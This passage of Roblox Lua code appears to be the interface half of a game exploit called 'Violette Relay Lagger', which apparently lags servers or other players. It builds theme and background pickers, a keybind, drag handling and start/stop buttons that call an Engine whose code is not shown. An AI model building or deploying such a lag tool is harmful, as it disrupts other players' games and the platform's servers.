startBtn.Font = Enum.Font.GothamBlack
startBtn.AutoButtonColor = false
startBtn.ZIndex = 4
startBtn.Parent = expanded
Instance.new("UICorner", startBtn).CornerRadius = UDim.new(0, 12)
local startStroke = Instance.new("UIStroke", startBtn)
startStroke.Color = C.white
startStroke.Thickness = 1
startStroke.Transparency = 0.7

-- BACKGROUND PICKER
local bgRow = Instance.new("Frame")
bgRow.Position = UDim2.new(0, 12, 0, 188)
bgRow.Size = UDim2.new(1, -24, 0, 54)
bgRow.BackgroundColor3 = C.dark
bgRow.BackgroundTransparency = 0.4
bgRow.ZIndex = 3
bgRow.Parent = expanded
Instance.new("UICorner", bgRow).CornerRadius = UDim.new(0, 12)

local bgTitle = Instance.new("TextLabel")
bgTitle.Position = UDim2.new(0, 14, 0, 4)
bgTitle.Size = UDim2.new(1, -28, 0, 12)
bgTitle.BackgroundTransparency = 1
bgTitle.Text = "BACKGROUND"
bgTitle.TextColor3 = C.gray
bgTitle.TextSize = 10
bgTitle.Font = Enum.Font.GothamBold
bgTitle.TextXAlignment = Enum.TextXAlignment.Left
bgTitle.ZIndex = 5
bgTitle.Parent = bgRow

local bgButtons = Instance.new("Frame")
bgButtons.Position = UDim2.new(0, 10, 0, 18)
bgButtons.Size = UDim2.new(1, -20, 0, 32)
bgButtons.BackgroundTransparency = 1
bgButtons.ZIndex = 4
bgButtons.Parent = bgRow
local layout = Instance.new("UIListLayout", bgButtons)
layout.FillDirection = Enum.FillDirection.Horizontal
layout.HorizontalAlignment = Enum.HorizontalAlignment.Left
layout.VerticalAlignment = Enum.VerticalAlignment.Center
layout.Padding = UDim.new(0, 6)

local bgBtnRefs = {}
local function refreshBgButtons()
	for _, e in ipairs(bgBtnRefs) do
		local sel = (e.id == (config.BackgroundId or ""))
		e.stroke.Color = sel and C.accent or Color3.fromRGB(55, 55, 65)
		e.stroke.Thickness = sel and 1.6 or 1
		e.lbl.TextColor3 = sel and C.accent or C.gray
	end
end

for _, opt in ipairs(BG_OPTIONS) do
	local btn = Instance.new("TextButton")
	btn.Size = UDim2.fromOffset(36, 30)
	btn.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
	btn.BorderSizePixel = 0
	btn.Text = ""
	btn.AutoButtonColor = false
	btn.ZIndex = 5
	btn.Parent = bgButtons
	Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 8)
	local stroke = Instance.new("UIStroke", btn)
	stroke.Color = Color3.fromRGB(55, 55, 65)
	stroke.Thickness = 1
	stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	if opt.id ~= "" then
		local thumb = Instance.new("ImageLabel", btn)
		thumb.Size = UDim2.new(1, 0, 1, 0)
		thumb.BackgroundTransparency = 1
		thumb.Image = "rbxassetid://" .. opt.id
		thumb.ScaleType = Enum.ScaleType.Crop
		thumb.ZIndex = 5
		Instance.new("UICorner", thumb).CornerRadius = UDim.new(0, 8)
	end
	local lbl = Instance.new("TextLabel", btn)
	lbl.Size = UDim2.new(1, 0, 1, 0)
	lbl.BackgroundTransparency = 1
	lbl.Text = opt.id == "" and "Off" or ""
	lbl.TextColor3 = C.gray
	lbl.TextSize = 10
	lbl.Font = Enum.Font.GothamBold
	lbl.ZIndex = 6
	btn.MouseButton1Click:Connect(function()
		applyBackground(opt.id); refreshBgButtons(); saveConfig()
	end)
	bgBtnRefs[#bgBtnRefs + 1] = { id = opt.id, stroke = stroke, lbl = lbl }
end
refreshBgButtons()

-- THEME SWITCHER
local themeRow = Instance.new("Frame")
themeRow.Name = "ThemeSwitcher"
themeRow.Position = UDim2.new(0, 12, 0, 250)
themeRow.Size = UDim2.new(1, -24, 0, 58)
themeRow.BackgroundColor3 = C.dark
themeRow.BackgroundTransparency = 0.4
themeRow.ZIndex = 3
themeRow.Parent = expanded
Instance.new("UICorner", themeRow).CornerRadius = UDim.new(0, 12)

local themeTitle = Instance.new("TextLabel")
themeTitle.Position = UDim2.new(0, 14, 0, 4)
themeTitle.Size = UDim2.new(1, -28, 0, 12)
themeTitle.BackgroundTransparency = 1
themeTitle.Text = "THEME"
themeTitle.TextColor3 = C.gray
themeTitle.TextSize = 10
themeTitle.Font = Enum.Font.GothamBold
themeTitle.TextXAlignment = Enum.TextXAlignment.Left
themeTitle.ZIndex = 5
themeTitle.Parent = themeRow

local chipHold = Instance.new("Frame")
chipHold.Position = UDim2.new(0, 10, 0, 20)
chipHold.Size = UDim2.new(1, -20, 0, 30)
chipHold.BackgroundTransparency = 1
chipHold.ZIndex = 5
chipHold.Parent = themeRow
local chipLay = Instance.new("UIListLayout", chipHold)
chipLay.FillDirection = Enum.FillDirection.Horizontal
chipLay.HorizontalAlignment = Enum.HorizontalAlignment.Left
chipLay.VerticalAlignment = Enum.VerticalAlignment.Center
chipLay.Padding = UDim.new(0, 6)
chipLay.SortOrder = Enum.SortOrder.LayoutOrder

local themeChips = {}
local function refreshThemeChips()
	local cur = tostring(config.ThemeName or "Purple")
	for name, btn in pairs(themeChips) do
		local on = (name == cur)
		local col = THEME_COLORS[name]
		btn.BackgroundColor3 = on and col or Color3.fromRGB(30, 30, 34)
		btn.TextColor3 = on and Color3.fromRGB(12, 10, 16) or Color3.fromRGB(180, 180, 190)
		local st = btn:FindFirstChildOfClass("UIStroke")
		if st and col then st.Color = col; st.Transparency = on and 0.1 or 0.45 end
	end
end

local accentElements = { strokes = {}, texts = {}, bgs = {} }
local function trackStroke(s) if s then accentElements.strokes[#accentElements.strokes + 1] = s end end
local function trackText(t) if t then accentElements.texts[#accentElements.texts + 1] = t end end
trackStroke(lockStroke); trackStroke(powerStroke); trackStroke(keyStroke)
trackStroke(streamerStroke); trackStroke(delayStroke)
trackText(sub); trackText(powerBox); trackText(delayBox)
for _, child in ipairs(powerCard:GetChildren()) do
	if child:IsA("TextButton") then trackStroke(child:FindFirstChildOfClass("UIStroke")) end
end

local function applyAccent(name)
	name = THEME_COLORS[name] and name or "Purple"
	config.ThemeName = name
	local col = THEME_COLORS[name]
	C.accent = col
	C.accentD = darkenAccent(col)
	C.input = themeInputColor(col)
	C.dark  = themeDarkColor(col)

	if bg and bg.Parent and bg.Visible and bg.Image ~= "" then
		TweenService:Create(bg, TweenInfo.new(0.25, Enum.EasingStyle.Quad), { ImageColor3 = bgTintFor(col) }):Play()
	end
	powerCard.BackgroundColor3 = C.dark
	keyRow.BackgroundColor3    = C.dark
	bgRow.BackgroundColor3     = C.dark
	themeRow.BackgroundColor3  = C.dark
	powerBox.BackgroundColor3  = C.input
	keyBtn.BackgroundColor3    = C.input
	delayBox.BackgroundColor3  = C.input
	minusBtn.BackgroundColor3  = C.input
	plusBtn.BackgroundColor3   = C.input
	if not config.MainLocked then
		lockBtn.BackgroundColor3 = C.dark
		minBtn.BackgroundColor3  = C.dark
	else
		minBtn.BackgroundColor3  = C.dark
	end
	for _, s in ipairs(accentElements.strokes) do
		if s and s.Parent then s.Color = col end
	end
	for _, t in ipairs(accentElements.texts) do
		if t and t.Parent then
			if t == powerBox or t == delayBox or t == sub then t.TextColor3 = col
			elseif t == keyBtn and listening then t.TextColor3 = col end
		end
	end
	if not lagging then
		startBtn.BackgroundColor3 = col
		miniStartBtn.BackgroundColor3 = col
	end
	if config.MainLocked then
		lockBtn.BackgroundColor3 = col
		lockStroke.Color = col
		lockStroke.Transparency = 0.1
	else
		lockStroke.Color = col
	end
	paintStreamer()
	refreshBgButtons()
	refreshThemeChips()
	saveConfig()
end

for i, name in ipairs(THEME_ORDER) do
	local col = THEME_COLORS[name]
	local b = Instance.new("TextButton")
	b.Size = UDim2.fromOffset(isMobile and 46 or 54, 26)
	b.BackgroundColor3 = Color3.fromRGB(30, 30, 34)
	b.BorderSizePixel = 0
	b.Text = name
	b.Font = Enum.Font.GothamBold
	b.TextSize = isMobile and 10 or 11
	b.TextColor3 = Color3.fromRGB(180, 180, 190)
	b.AutoButtonColor = false
	b.LayoutOrder = i
	b.ZIndex = 6
	b.Parent = chipHold
	Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
	local st = Instance.new("UIStroke", b)
	st.Color = col
	st.Thickness = 1
	st.Transparency = 0.45
	st.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	Instance.new("UITextSizeConstraint", b).MaxTextSize = isMobile and 10 or 11
	b.MouseButton1Click:Connect(function() applyAccent(name) end)
	themeChips[name] = b
end
refreshThemeChips()

-- START/STOP WIRING (REAL ENGINE)
local function paintRunning()
	tween(startBtn, 0.15, { BackgroundColor3 = C.green })
	startBtn.Text = "STOP"
	miniStartBtn.Text = "STOP"
	tween(miniStartBtn, 0.15, { BackgroundColor3 = C.green })
end
local function paintIdle()
	tween(startBtn, 0.15, { BackgroundColor3 = C.accent })
	startBtn.Text = "START"
	miniStartBtn.Text = "START"
	tween(miniStartBtn, 0.15, { BackgroundColor3 = C.accent })
end

local function startLagging()
	if lagging then return end
	lagging = true
	Engine.customPower = config.Intensity
	Engine.power = config.Intensity
	Engine.custom = config.Delay
	Engine.delay = config.Delay
	Engine.cache = nil
	Engine.start()
	paintRunning()
end
local function stopLagging()
	if not lagging then return end
	lagging = false
	Engine.stop()
	paintIdle()
end
startBtn.MouseButton1Click:Connect(function()
	if lagging then stopLagging() else startLagging() end
end)
miniStartBtn.MouseButton1Click:Connect(function()
	if lagging then stopLagging() else startLagging() end
end)
UserInputService.InputBegan:Connect(function(input, gp)
	if listening then return end
	local isPad = input.UserInputType.Name:match("^Gamepad%d") ~= nil
	if isPad then
		if isGamepadKey(config.Keybind) and input.KeyCode.Name == config.Keybind then
			if lagging then stopLagging() else startLagging() end
		end
	elseif not gp and input.UserInputType == Enum.UserInputType.Keyboard and input.KeyCode.Name == config.Keybind then
		if lagging then stopLagging() else startLagging() end
	end
end)

-- MINIMIZE / EXPAND
local function applyMinimized()
	if config.Minimized then
		main.Size = UDim2.fromOffset(GUI_W, MINI_H)
		expanded.Visible = false
		miniBar.Visible = true
		minBtn.Text = "+"
	else
		main.Size = UDim2.fromOffset(GUI_W, GUI_H)
		expanded.Visible = true
		miniBar.Visible = false
		minBtn.Text = "-"
	end
end
minBtn.MouseButton1Click:Connect(function()
	config.Minimized = not config.Minimized
	applyMinimized(); saveConfig()
end)

-- DRAG
local dragging, dragStart, startPos, touchIndex = false
local function clampPos(pos)
	local cam = workspace.CurrentCamera
	local vs = cam and cam.ViewportSize or Vector2.new(1920, 1080)
	local inset = GuiService:GetGuiInset()
	local x = math.clamp(pos.X.Offset + pos.X.Scale * vs.X, 0, math.max(0, vs.X - main.AbsoluteSize.X))
	local y = math.clamp(pos.Y.Offset + pos.Y.Scale * (vs.Y - inset.Y), 0, math.max(0, vs.Y - inset.Y - main.AbsoluteSize.Y))
	return UDim2.fromOffset(x, y)
end
main.InputBegan:Connect(function(input)
	if config.MainLocked then return end
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPos = main.Position
		touchIndex = input.UserInputType == Enum.UserInputType.Touch and input.UserInputIndex or nil
	end
end)
UserInputService.InputChanged:Connect(function(input)
	if not dragging then return end
	local isTouch = input.UserInputType == Enum.UserInputType.Touch
	if isTouch or input.UserInputType == Enum.UserInputType.MouseMovement then
		if isTouch and touchIndex and input.UserInputIndex ~= touchIndex then return end
		local delta = input.Position - dragStart
		main.Position = clampPos(UDim2.new(
			startPos.X.Scale, startPos.X.Offset + delta.X,
			startPos.Y.Scale, startPos.Y.Offset + delta.Y
		))
	end
end)
UserInputService.InputEnded:Connect(function(input)
	if not dragging then return end
	local isTouch = input.UserInputType == Enum.UserInputType.Touch
	if isTouch or input.UserInputType == Enum.UserInputType.MouseButton1 then
		if isTouch and touchIndex and input.UserInputIndex ~= touchIndex then return end
		dragging = false
		touchIndex = nil
		config.MainX = main.Position.X.Offset
		config.MainY = main.Position.Y.Offset
		saveConfig()
	end
end)

-- INIT
applyMinimized()
paintIdle()
applyAccent(config.ThemeName)
paintStreamer()
refreshStreamerMasks()
print("[VIOLETTE RELAY LAGGER] loaded with real RELAY engine")